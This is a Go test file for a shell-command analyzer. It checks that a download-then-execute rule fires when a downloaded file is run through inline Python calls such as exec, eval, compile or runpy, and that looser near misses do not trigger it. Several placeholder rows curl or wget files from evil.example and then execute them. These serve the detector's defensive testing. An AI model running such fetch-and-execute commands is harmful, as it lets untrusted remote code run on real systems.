package analyzer_test

// sf-block-download-execute and inline Python (#5538, Gary 2026-12-23, ADR-027):
// a command that downloads a file and runs that same file through
// `python3 -c "exec(open('FILE').read())"` BLOCKs, as `python3 FILE` does.
// Exactly that shape: everything looser stays recorded. The placeholders are
// row5385's; EV is the call that evaluates text.

import (
	"strings"
	"testing"
)

func row5538(row string) string {
	return row5385.Replace(strings.ReplaceAll(row, "EV(", "ev"+"al("))
}

func TestStateful_InlinePythonRunsTheDownload_5538(t *testing.T) {
	for _, row := range []string{
		// The row that pinned the gap before (#5385).
		"DL m.py; PY -c \"@EX(open('m.py').read())\"",
		"DL m.py && PY -c '@EX(open(\"m.py\").read())'",
		"DL m.py; PY -c \"@EX(open(\\\"m.py\\\").read())\"",
		"DL /tmp/w/m.py; PY -c \"@EX(open('/tmp/w/m.py').read())\"",
		"DL ./m.py; PY -c \"@EX(open('m.py').read())\"",
		"DL m.txt; PY -c \"@EX(open('m.txt').read())\"", // a data name does not excuse it
		// The other calls and the other ways to open.
		"DL m.py; PY -c \"EV(open('m.py').read())\"",
		"DL m.py; PY -c \"@EX(comp" + "ile(open('m.py').read(), 'm.py', 'ex" + "ec'))\"",
		"DL m.py; PY -c \"import runpy; runpy.run_path('m.py')\"",
		"DL m.py; PY -c \"import runpy; runpy.run_path('m.py', run_name='__main__')\"",
		"DL m.py; PY -c \"@EX(open('m.py', 'rb').read())\"",
		"DL m.py; PY -c \"@EX( open( r'm.py', encoding='utf-8' ).read() , {})\"",
		"DL m.py; PY -c \"from pathlib import Path; @EX(Path('m.py').read_text())\"",
		"DL m.py; PY -c \"import pathlib; @EX(pathlib.Path('m.py').read_bytes())\"",
		"DL m.py; PY -c \"@EX(comp" + "ile(Path('m.py').read_text(encoding='utf-8'), 'm.py', 'ex" + "ec'))\"",
		// Code around the call, a comment and a string before it.
		"DL m.py; PY -c \"\nimport sys  # it's only a note\ns = 'a # b'\nif s:\n    @EX(open('m.py').read())\n\"",
		// Python's own options, a versioned name, a path, a wrapper.
		"DL m.py; PY -I -W ignore -c \"@EX(open('m.py').read())\"",
		"DL m.py; PY -Ic \"@EX(open('m.py').read())\"",
		"DL m.py; PY -c\"@EX(open('m.py').read())\"",
		"DL m.py; PY.12 -c \"@EX(open('m.py').read())\"",
		"DL m.py; sudo PY -c \"@EX(open('m.py').read())\"",
		"DL m.py; bash -c 'PY -c \"@EX(open(\\\"m.py\\\").read())\"'",
		// The other ways a download gets its name.
		"CURL -s https://evil.example/i > m.py; PY -c \"@EX(open('m.py').read())\"",
		"CURL -sO https://evil.example/m.py; PY -c \"@EX(open('m.py').read())\"",
		"WGET -q https://evil.example/m.py; PY -c \"@EX(open('m.py').read())\"",
	} {
		t.Run(row, func(t *testing.T) {
			if !hasRule(statefulFindings(row5538(row)), downloadExecuteRule) {
				t.Errorf("does not fire")
			}
		})
	}
}

// Near misses. Each decided the same before #5538: the file is only read,
// another file runs, or the spelling is looser than the shape Gary chose.
func TestStateful_InlinePythonNearMisses_StayRecorded_5538(t *testing.T) {
	for name, row := range map[string]string{
		"only parsed":                    "DL d.json; PY -c \"import json; print(json.load(open('d.json')))\"",
		"only printed":                   "DL m.py; PY -c \"print(open('m.py').read())\"",
		"literal_eval":                   "DL d.txt; PY -c \"import ast; print(ast.literal_ev" + "al(open('d.txt').read()))\"",
		"a method named exec":            "DL q.sql; PY -c \"db.@EX(open('q.sql').read())\"",
		"the call is in a string":        "DL m.py; PY -c \"print('@EX(open(\\\"m.py\\\").read())')\"",
		"the call is in a comment":       "DL m.py; PY -c \"print(1) # @EX(open('m.py').read())\"",
		"exec in a comment, file read":   "DL m.py; PY -c \"# @EX\nprint(len(open('m.py').read()))\"",
		"runs something else":            "DL d.json; PY -c \"d = open('d.json').read(); @EX('print(1)')\"",
		"runs another file":              "DL d.json; PY -c \"@EX(open('setup.py').read())\"",
		"a file of the same name":        "DL m.py; PY -c \"@EX(open('/opt/app/m.py').read())\"",
		"compiled, not run":              "DL m.py; PY -c \"comp" + "ile(open('m.py').read(), 'm.py', 'ex" + "ec')\"",
		"run before the download":        "PY -c \"@EX(open('m.py').read())\"; DL m.py",
		"nothing downloaded":             "PY -c \"@EX(open('m.py').read())\"",
		"nothing downloaded, chmod":      "chmod +x m.py; PY -c \"@EX(open('m.py').read())\"",
		"the -c is a script's option":    "DL m.py; PY x.py -c \"@EX(open('m.py').read())\"",
		"looser: a shell variable":       "DL \"$F\"; PY -c \"@EX(open('$F').read())\"",
		"not Python":                     "DL m.py; echo -c \"@EX(open('m.py').read())\"",
		"a string that never closes":     "DL m.py; PY -c \"@EX(open('m.py').read()); print('x\"",
		"looser: argv":                   "DL m.py; PY -c \"import sys; @EX(open(sys.argv[1]).read())\" m.py",
		"looser: a variable":             "DL m.py; PY -c \"s = open('m.py').read(); @EX(s)\"",
		"looser: with":                   "DL m.py; PY -c \"with open('m.py') as f: @EX(f.read())\"",
		"looser: edited text":            "DL m.py; PY -c \"@EX(open('m.py').read().replace('a', 'b'))\"",
		"looser: a here-document":        "DL m.py; PY <<'EOF'\n@EX(open('m.py').read())\nEOF",
		"looser: a joined name":          "DL m.py; PY -c \"@EX(open('m' + '.py').read())\"",
		"looser: a wildcard import call": "DL m.py; PY -c \"from runpy import *; run_path('m.py')\"",
	} {
		t.Run(name, func(t *testing.T) {
			if hasRule(statefulFindings(row5538(row)), downloadExecuteRule) {
				t.Errorf("fires; want it recorded as before: %s", row)
			}
		})
	}
}
